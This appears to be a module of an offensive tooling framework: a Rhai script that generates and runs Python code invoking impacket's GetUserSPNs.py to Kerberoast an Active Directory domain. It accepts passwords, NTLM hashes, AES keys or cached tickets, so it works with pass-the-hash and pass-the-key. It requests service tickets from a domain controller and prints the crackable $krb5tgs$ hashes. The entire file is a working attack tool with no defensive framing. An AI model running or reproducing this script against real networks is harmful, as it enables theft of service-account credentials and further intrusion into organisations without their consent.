// kerb_roast.rhai - Kerberoast via GetUserSPNs.py.
// args: panel domain user secret kdc [target_user] [port]

let venv = "./data/ad_bridge";
let domain = args[1];
let user = args[2];
let secret = args[3];
let kdc = args[4];
let target = "";
if args.len() > 5 { target = args[5]; }
let kport = "88";
if args.len() > 6 && args[6] != "" { kport = args[6]; }
if domain == "" || user == "" || secret == "" || kdc == "" {
    return "ERROR usage: kerb_roast panel domain user secret kdc [target_user] [port]";
}
let b64_venv = internal_base64_encode(venv);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);
let b64_kdc = internal_base64_encode(kdc);
let b64_target = internal_base64_encode(target);
let b64_kport = internal_base64_encode(kport);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess\nvenv, domain, user, secret, kdc, target, kport = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + ", " + "_b64d(\"" + b64_kdc + "\")" + ", " + "_b64d(\"" + b64_target + "\")" + ", " + "_b64d(\"" + b64_kport + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'GetUserSPNs.py'))\nif not ex:\n    print('ROAST_ERR impacket examples not found - run ad_bridge_setup first'); sys.exit(0)\nccache = os.path.join(venv, user + '.ccache')\nenv = dict(os.environ); env['KRB5CCNAME'] = ccache\noutfile = os.path.join(venv, 'roast.txt')\nauth = domain + '/' + user\nif os.path.exists(ccache):\n    cmd = [sys.executable, ex[0], auth, '-k', '-no-pass', '-dc-ip', kdc, '-outputfile', outfile]\nelif secret.startswith('rc4:'):\n    cmd = [sys.executable, ex[0], auth, '-hashes', ':' + secret[4:], '-dc-ip', kdc, '-outputfile', outfile]\nelif secret.startswith('aes256:') or secret.startswith('aes128:'):\n    cmd = [sys.executable, ex[0], auth, '-aesKey', secret.split(':', 1)[1], '-dc-ip', kdc, '-outputfile', outfile]\nelse:\n    pw = secret[3:] if secret.startswith('pw:') else secret\n    cmd = [sys.executable, ex[0], auth + ':' + pw, '-dc-ip', kdc, '-outputfile', outfile]\nif target != '':\n    cmd += ['-request-user', target]\nr = subprocess.run(cmd, capture_output=True, text=True, env=env, timeout=240)\nlines = []\nif os.path.exists(outfile):\n    lines = [l for l in open(outfile).read().splitlines() if l.startswith('$krb5tgs$')]\n    os.remove(outfile)\nif lines:\n    print('ROAST_OK count=' + str(len(lines)))\n    print('\\n'.join(lines))\nelse:\n    tail = (r.stderr or r.stdout or '').strip().splitlines()\n    print('ROAST_EMPTY ' + (tail[-1] if tail else 'no tickets')[:300])\n";
return internal_python_in_venv(venv, code);
